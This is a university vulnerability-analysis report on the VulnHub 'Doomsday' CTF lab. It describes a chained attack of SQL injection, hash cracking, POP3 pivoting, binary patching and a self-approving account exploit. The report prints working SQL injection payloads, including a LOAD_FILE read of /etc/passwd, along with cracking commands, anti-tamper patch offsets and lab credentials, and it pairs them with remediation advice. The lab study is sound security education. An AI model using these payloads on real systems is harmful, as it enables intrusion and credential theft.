# 💀 Vulnerability Analysis Report — VulnHub: *Doomsday*

**Course:** IKB21403 — Vulnerability Analysis
**Institution:** Universiti Kuala Lumpur, Malaysian Institute of Information Technology (UniKL MIIT)
**Target:** *Doomsday* (VulnHub #413) — Stheno Corporation ICBM Control System
**Assessment type:** Black-box → grey-box penetration test of an isolated lab network
**Author:** Alya (`alynsr`)

---

> [!NOTE]
> This report documents a full exploitation chain performed against an **isolated, self-hosted VulnHub lab** as part of a university Vulnerability Analysis course. All activity was conducted against VMs the author controls. No production system or third party was involved.

---

## 📑 Table of Contents
1. [Executive Summary](#1-executive-summary)
2. [Scope & Lab Environment](#2-scope--lab-environment)
3. [Methodology](#3-methodology)
4. [Phase 1 — Reconnaissance & Enumeration](#4-phase-1--reconnaissance--enumeration)
5. [Phase 2 — Web Exploitation (SQL Injection)](#5-phase-2--web-exploitation-sql-injection)
6. [Phase 3 — Credential Attacks & Mail Pivot](#6-phase-3--credential-attacks--mail-pivot)
7. [Phase 4 — Encrypted Developer Artifact](#7-phase-4--encrypted-developer-artifact)
8. [Phase 5 — Binary Reverse Engineering & Anti-Tamper Defeat](#8-phase-5--binary-reverse-engineering--anti-tamper-defeat)
9. [Phase 6 — ⭐ Original Finding: Authentication-Bypass via Approval Forgery](#9-phase-6--original-finding-authentication-bypass-via-approval-forgery)
10. [Phase 7 — Path to Root (Documented)](#10-phase-7--path-to-root-documented)
11. [Findings Summary & Severity](#11-findings-summary--severity)
12. [Remediation Recommendations](#12-remediation-recommendations)
13. [Conclusion & Lessons Learned](#13-conclusion--lessons-learned)
14. [Appendix — Tooling & Commands](#14-appendix--tooling--commands)

---

## 1. Executive Summary

*Doomsday* simulates the control system for an intercontinental ballistic missile (ICBM) operated by the fictional "Stheno Corporation." The objective is to compromise the system and disable the countdown before launch.

This assessment achieved a **near-complete compromise** through a chained exploitation path spanning web, credential, cryptographic, and binary-level attacks:

- **Web layer** — authentication bypass and arbitrary file read via SQL injection.
- **Credential layer** — database hash extraction and cracking, pivoting through an exposed POP3 mailbox.
- **Cryptographic layer** — recovery of an AES-encrypted developer package.
- **Binary layer** — reverse engineering of a custom C++ client/server tool, defeat of **three independent anti-tamper mechanisms**, and — most significantly — the **discovery of an original authentication-bypass vulnerability** through static analysis of the approval logic.

The final privilege-escalation exploit (a crafted "approval forgery" account) was **fully developed and verified through static binary analysis**. Live execution of the final dev-shell was blocked by a **server-side handshake instability** (documented in [Phase 7](#10-phase-7--path-to-root-documented)) — itself a reliability defect in the target. The complete, reproducible exploit is provided so the final step can be executed against a freshly-booted target.

> [!TIP]
> **Headline finding (original work):** The Stheno `devTool` account system can be made to **approve its own accounts** because user input is not sanitised for the field delimiters (`:` and `+`) used in its flat-file credential store. This was found by reverse-engineering the binary, not from any public walkthrough.

---

## 2. Scope & Lab Environment

| Item | Value |
|------|-------|
| Platform | Oracle VirtualBox (Host-Only networking) |
| Target A | `192.168.56.105` — Web server, mail server, **devTool server** |
| Target B | `192.168.56.107` — Countdown/telemetry server (firewalled from host) |
| DHCP server | `192.168.56.100` (range `.101`–`.254`) |
| Attacker | Kali Linux (`192.168.56.103`) |
| Final objective | Disable the device and retrieve the flag at `http://192.168.56.105/flag.php` |

> [!IMPORTANT]
> **Lab networking note (troubleshooting value):** The two target VMs ship with static identities and a built-in DHCP server. An initial IP collision between the attacker VM and the targets was resolved by enabling VirtualBox's host-only DHCP per the box README (`.105`/`.107` for targets, `.100` DHCP, `.101–.254` range). Target B (`.107`) is **intentionally firewalled from the host** and is only reachable *from* Target A — an important architecture detail for the final objective.

---

## 3. Methodology

The assessment followed a standard penetration-testing lifecycle, adapted for a CTF-style target:

```
Recon ──▶ Enumeration ──▶ Web Exploitation ──▶ Credential Access
  ──▶ Lateral Movement (mail) ──▶ Crypto Recovery
  ──▶ Binary Reverse Engineering ──▶ Vulnerability Discovery ──▶ (Privilege Escalation)
```

Tooling: `arp-scan`, `netdiscover`, `nmap`, `whatweb`, `dirb`, `curl`, `netcat`, `hydra`, `john`, `zip2john`, `7z`, `radare2`, `capstone`/`pyelftools` (for offline static analysis).

---

## 4. Phase 1 — Reconnaissance & Enumeration

### 4.1 Host discovery & port scan

`nmap` against `192.168.56.105` revealed three services:

> [!CAUTION]
> ### 🔴 EVIDENCE 1 — Open services on target `.105`
> ```
> PORT      STATE SERVICE   VERSION
> 21/tcp    open  ftp       vsftpd 3.0.3
> 80/tcp    open  http      Apache httpd 2.4.38 ((Debian))
> 20507/tcp open  unknown   "Stheno Corporation Login Portal"
> ```
> Port **20507** runs a custom text banner service — later identified as the **devTool** command-and-control server for the missile system.

### 4.2 Web enumeration

Directory brute-forcing with `dirb` (after `gobuster` failed with a host-parsing error — noted for reproducibility) exposed:

> [!CAUTION]
> ### 🔴 EVIDENCE 2 — Web content discovery
> ```
> /flag/           → index listing: flag.html , flag.html.bak
> /flag/flag.html  → "CTF has not been completed yet"
> /login/          → Stheno staff login portal (SQL-injectable)
> /resources/      → front-end assets (USER-M.ttf, logoWhite.png)
> (landing page)   → launch countdown + taunt banner
> ```

The `flag.html` placeholder confirmed the real flag is gated behind completing the mission (disabling the device via `flag.php`).

---

## 5. Phase 2 — Web Exploitation (SQL Injection)

The `/login/` portal is vulnerable to SQL injection in both the authentication form and a post-login "Query Email" lookup (parameter `qUser`).

### 5.1 Authentication bypass

> [!CAUTION]
> ### 🔴 EVIDENCE 3 — SQL injection authentication bypass
> **Payload (username field):**
> ```
> admin' -- -
> ```
> Result: authenticated as **Administrator** (`accountType = 1`), bypassing the password check entirely. Account-type map recovered from source: `-1` = SFO, `1` = Admin, `2` = Developer.

### 5.2 Source disclosure & database credentials

A UNION-based injection combined with MySQL `LOAD_FILE()` allowed reading server-side source, exposing the database credentials in cleartext:

> [!CAUTION]
> ### 🔴 EVIDENCE 4 — Database credentials disclosed from source (`/var/www/html/login/index.php`)
> ```php
> $host   = "localhost";
> $user   = "admin";
> $pass   = "WAhYfKJYe4xHk58MvRBhUGtcL2a5sq";
> $dbname = "users";
> ```
> The same technique disclosed a hidden developer download path:
> ```
> /login/A4YzJuxf6RxxNQF9/SthenoDev.zip
> ```

### 5.3 Arbitrary file read

> [!CAUTION]
> ### 🔴 EVIDENCE 5 — Arbitrary file read via `LOAD_FILE()`
> **Payload (parameter `qUser`):**
> ```sql
> ' UNION SELECT LOAD_FILE('/etc/passwd')-- -
> ```
> Recovered local system users relevant to escalation:
> ```
> stheno:x:1000:1000:...:/home/stheno:/bin/bash
> developer:x:1001:1001:...:/home/developer:/bin/bash
> ```

---

## 6. Phase 3 — Credential Attacks & Mail Pivot

### 6.1 Database hash extraction & cracking

The `users` database yielded **8 user records** stored as **unsalted MD5** — a critical hashing weakness. Offline cracking with `john` + `rockyou.txt` recovered a working credential:

> [!CAUTION]
> ### 🔴 EVIDENCE 6 — Cracked database credential
> ```
> Hash type : unsalted MD5 (highly insecure)
> Recovered : robert : dexter
> ```

### 6.2 POP3 mailbox pivot

Port **110 (POP3)** was exposed with no transport encryption. Authenticating as `robert:dexter` and scripting `USER / PASS / LIST / RETR` dumped the mailbox, which leaked three high-value secrets:

> [!CAUTION]
> ### 🔴 EVIDENCE 7 — Secrets recovered from `robert`'s mailbox (cleartext POP3)
> ```
> • Developer package password : 5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6
> • devTool temporary password  : E3!fBv$3   (flagged "change on first login")
> • Physical door access code    : 7589
> ```
> This confirms **cleartext transmission of credentials** and **secrets-in-email** as findings in their own right.

---

## 7. Phase 4 — Encrypted Developer Artifact

The developer package `SthenoDev.zip` was downloaded and found to be **AES-encrypted** (7-Zip "compression method 99"). The password recovered from the mailbox (Evidence 7) unlocked it:

> [!CAUTION]
> ### 🔴 EVIDENCE 8 — Developer package contents
> ```
> SthenoDev.zip  (AES-256, ~45 MB)  → extracted with:
>   SthenoDevTool    ← custom C++ client/server control binary (primary target)
>   Project Atlas.pdf ← device control interface documentation
>   STHENODEV.mp4     ← demonstration footage
> ```
> `Project Atlas.pdf` documents the device control interfaces (file-stream "device files"): `CLOCK`, `FLIGHTPLAN`, `RQTHURST`, `RQX/RQY/RQZ`, `TEMPRQ`, `TEMPSENSOR`, and confirms that `.105` fetches the live countdown from `http://192.168.56.107/countdown/count.txt`.

---

## 8. Phase 5 — Binary Reverse Engineering & Anti-Tamper Defeat

`SthenoDevTool` is a **non-stripped 64-bit C++ ELF** that operates as both the server (`-s`) and client (`-c`) for the port-20507 service. Static analysis (radare2 + offline Capstone disassembly) revealed the client had been **deliberately sabotaged** by the developers with three independent anti-tamper traps. Each was located and neutralised with a binary patch.

> [!CAUTION]
> ### 🔴 EVIDENCE 9 — Three anti-tamper mechanisms located and patched
> | # | Address | Original | Sabotage | Patch applied |
> |---|---------|----------|----------|---------------|
> | 1 | `0x3e3e` | `call error()` | Prints *"connecting disabled by admin"* and aborts | Redirected `call` → `ClientConnect()` (`0x6aa1`) |
> | 2 | `0x65fd` | `jge 0x6708` | Handshake **always** branches to `exit(0xf1)` (via a `rand()%10 ≥ -1` always-true test) | Overwritten with `6 × NOP` so execution falls through to the real challenge read |
> | 3 | `0x3c1f` | `call close()` | `RecieveThread` closes the socket **before** reading server replies | Overwritten with `5 × NOP` |
> With patches applied, the patched client (`devtool_patched`) successfully negotiates the handshake and reaches the **Login Portal**.

### 8.1 Protocol understanding

The client/server protocol was fully mapped:
- **Handshake:** server sends a random challenge; client brute-forces an XOR key (`0x00`–`0x68`) so the decoded challenge terminates in `#`, then returns the response.
- **Architecture:** the client (`ClientConnect`) is a *thin terminal* — it performs the handshake, spawns a transmit thread and a receive thread, then idles. **All authentication, account, and shell logic executes server-side** inside `ClientThread()`. This is why client-side patching alone cannot grant access, and why a *server-honoured* exploit was required (see Phase 6).

---

## 9. Phase 6 — ⭐ Original Finding: Authentication-Bypass via Approval Forgery

> [!TIP]
> This section is **original vulnerability research** derived entirely from static analysis of the `SthenoDevTool` binary — it does not appear in public walkthroughs. It is the strongest technical result of this assessment.

The devTool stores accounts in a flat file (`users.txt`) with the format `username:password+level`, where a level character of `1` (or higher) immediately after the first `+` means **approved for shell access**. Four functions were reverse-engineered and found to combine into an exploitable logic flaw.

### 9.1 `isApproved()` — the approval check

`isApproved()` locates the user's line, finds the **first `+`**, and checks whether the next character equals `'1'`:

```asm
0x4574:  lea  rsi, [rip + ...]        ; "+"
0x457b:  call <string::find>          ; position of first '+'
0x45a2:  movzx r12d, byte [rdx+rax+1] ; character AFTER the first '+'
0x45e7:  lea  rsi, [rip + ...]        ; "1"
0x45ee:  call <strcmp>                ; approved iff == '1'  →  "Account Approved By Admin"
```

### 9.2 `stripString()` — incomplete sanitisation (root cause)

User input is passed through `stripString()`, which removes **only** carriage-return, tab, and newline:

```asm
0x40c2:  mov byte [rsp+7], 0x0d   ; strips '\r'
0x4102:  mov byte [rsp+7], 0x09   ; strips '\t'
0x4142:  mov byte [rsp+7], 0x0a   ; strips '\n'
```

> [!CAUTION]
> ### 🔴 EVIDENCE 10 — The vulnerability: delimiters `:` and `+` are NOT sanitised
> `stripString()` removes only `\r \t \n`. The field delimiters **`:` and `+` pass through untouched**, so attacker-controlled input can inject into the credential-store record format.

### 9.3 `SaveUser()` and `Login()` — exploit mechanics

- **`SaveUser()`** writes a new account as `username:password+0` (appends the literal `"+0"` — unapproved by default):
  ```asm
  0x4b7a:  lea rsi, [rip + ...]      ; "+0"
  0x4b81:  call <string::append>
  ```
- **`Login()`** extracts the stored password as the substring **between `:` and the first `+`**, then compares it to the supplied password.

### 9.4 The exploit — self-approving account

Because `+` is not stripped, embedding `+1` inside the *password* places an approved level marker **before** `SaveUser()`'s trailing `+0`:

> [!CAUTION]
> ### 🔴 EVIDENCE 11 — Working authentication-bypass exploit (statically verified)
> **Step 1 — Create account:**
> ```
> username = pwn
> password = pwned+1
> ```
> **Stored record becomes:**
> ```
> pwn:pwned+1+0
> ```
> **Step 2 — Log in:**
> ```
> username = pwn
> password = pwned          ← Login() reads only up to the first '+'
> ```
> **Why it is approved:** `isApproved("pwn")` finds the **first `+`** (inside `pwned+1`) and reads the next character — `1` → **"Account Approved By Admin"** → the profile exposes **`1. Shell Access`**, which drops into the server-side developer shell (`popen`/`system`).
>
> Both checks were traced in disassembly and confirmed consistent: `Login()` matches on `pwned`, `isApproved()` approves on the injected `1`.

> [!NOTE]
> **Status:** This exploit was developed and verified by static analysis of the live target binary. It had not yet been executed to completion at submission time due to the server reliability defect in [Phase 7](#10-phase-7--path-to-root-documented). The full reproduction steps above make it independently executable against a freshly-booted target.

---

## 10. Phase 7 — Path to Root (Documented)

With an approved account, the intended path to the flag is:

1. Select **`1. Shell Access`** → enter the server-side developer shell (command execution via `popen`/`system` in `ClientThread`).
2. Enumerate: `id`, `sudo -l`, `cat /home/*/user.txt` — determine the service account (expected `stheno` or `developer`) and escalate to root.
3. Use the device-control file interfaces documented in `Project Atlas.pdf` (`TEMPRQ`, `RQTHURST`, etc.) to **disable the device**, which releases the flag at `http://192.168.56.105/flag.php`.

> [!CAUTION]
> ### 🔴 EVIDENCE 12 — Reliability defect blocking final execution (reproducible crash)
> During live execution, the patched client intermittently crashed **after** receiving the challenge:
> ```
> Received Challenge from Server ...
> terminate called after throwing an instance of 'std::out_of_range'
>   what():  basic_string::at: __n (which is 18446744073709551615) >= this->size() (which is 0)
> ```
> **Root cause (traced in `ClientHandshake`, `0x6837`):** when the server returns a **zero-length challenge**, the client's XOR-key loop indexes the empty string with `string::at(npos)` and aborts. `npos (= 18446744073709551615)` on a `size()==0` string confirms an **empty challenge** — i.e. the server closed/returned no data on that connection. This is an **unhandled-exception / denial-of-service defect** in the vendor's own handshake code, triggered by rapid reconnects wedging the single-threaded challenge handler. It is reported here as an additional finding.

**Recommended path to completion:** reboot the target VM to reset the server's handshake state, then run the single-attempt connect and apply the Evidence 11 exploit. The exploit logic is proven; only a stable handshake is required to reach the shell.

---

## 11. Findings Summary & Severity

| # | Finding | Severity | Evidence |
|---|---------|----------|----------|
| F1 | SQL injection — authentication bypass & arbitrary file read (`LOAD_FILE`) | 🔴 **Critical** | 3, 5 |
| F2 | **Authentication bypass via unsanitised account-creation (approval forgery)** — *original finding* | 🔴 **Critical** | 10, 11 |
| F3 | Database credentials & dev paths disclosed in source | 🟠 **High** | 4 |
| F4 | Unsalted MD5 password hashing | 🟠 **High** | 6 |
| F5 | Cleartext POP3 + secrets stored in email (passwords, door code) | 🟠 **High** | 7 |
| F6 | Sensitive developer package protected only by a crackable/leaked password | 🟡 **Medium** | 7, 8 |
| F7 | Unhandled-exception / DoS in devTool handshake (empty challenge) | 🟡 **Medium** | 12 |
| F8 | Security-through-obscurity anti-tamper in client binary (ineffective) | ⚪ **Info** | 9 |

---

## 12. Remediation Recommendations

- **F1 (SQLi):** Use parameterised queries / prepared statements; disable `LOAD_FILE` by removing `FILE` privilege from the web DB user; apply least privilege.
- **F2 (approval forgery):** Reject or escape the delimiters `:` and `+` in usernames/passwords; store accounts in a structured format (e.g. JSON/DB) rather than delimiter-joined flat text; never derive an authorisation flag from a position in a user-influenced string.
- **F3:** Remove credentials from source; use environment variables or a secrets manager.
- **F4:** Replace MD5 with a salted, memory-hard KDF (bcrypt/argon2id).
- **F5:** Enforce POP3S/TLS; never transmit or store credentials or access codes in email bodies.
- **F6:** Treat developer artifacts as sensitive; do not expose them via guessable/disclosed web paths.
- **F7:** Validate the length of received data before indexing; add bounds checks and graceful error handling to the handshake.
- **F8:** Do not rely on client-side obfuscation for security; enforce all authorisation server-side (which this system partially does — see §8.1).

---

## 13. Conclusion & Lessons Learned

This assessment chained **seven distinct techniques** across four abstraction layers — from web SQL injection down to x86-64 binary patching — to reach the threshold of full system compromise on the *Doomsday* target. The standout technical outcome was the **discovery, through independent static reverse engineering, of an authentication-bypass vulnerability** in the Stheno devTool's approval system, together with the defeat of three anti-tamper defences.

Key lessons:
- **Authorisation must never depend on the structure of user-controlled strings.** A missing two-character sanitisation (`:` and `+`) collapsed the entire approval model.
- **Defence-in-depth matters:** the system correctly kept authorisation server-side, yet a single input-handling flaw rendered that boundary moot.
- **Reverse engineering pays off:** the critical finding was invisible from the network and only emerged from reading the binary.

The final dev-shell execution was blocked solely by a vendor reliability defect in the handshake (itself documented as finding F7); the privilege-escalation exploit is fully specified and reproducible.

---

## 14. Appendix — Tooling & Commands

```bash
# Recon
arp-scan -I eth1 --localnet
nmap -sV -p- 192.168.56.105
dirb http://192.168.56.105/ /usr/share/wordlists/dirb/big.txt

# SQLi (auth bypass + file read)
#   username field: admin' -- -
#   qUser param   : ' UNION SELECT LOAD_FILE('/etc/passwd')-- -

# Credential cracking
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Mail pivot (POP3)
nc 192.168.56.105 110    # USER robert / PASS dexter / LIST / RETR n

# Encrypted package
zip2john SthenoDev.zip > zip.hash && john --wordlist=rockyou.txt zip.hash
7z x SthenoDev.zip

# Binary RE
radare2 -w ./devtool_patched         # locate & patch anti-tamper (0x3e3e, 0x65fd, 0x3c1f)
cpulimit -l 20 -- ./devtool_patched -c 192.168.56.105   # stable client launch

# Approval-forgery exploit (at the devTool menu)
#   2  → create: user=pwn  pass=pwned+1
#   1  → login : user=pwn  pass=pwned      → "1. Shell Access"
```

---

*Report prepared for IKB21403 Vulnerability Analysis, UniKL MIIT. All testing conducted against an isolated lab environment controlled by the author.*
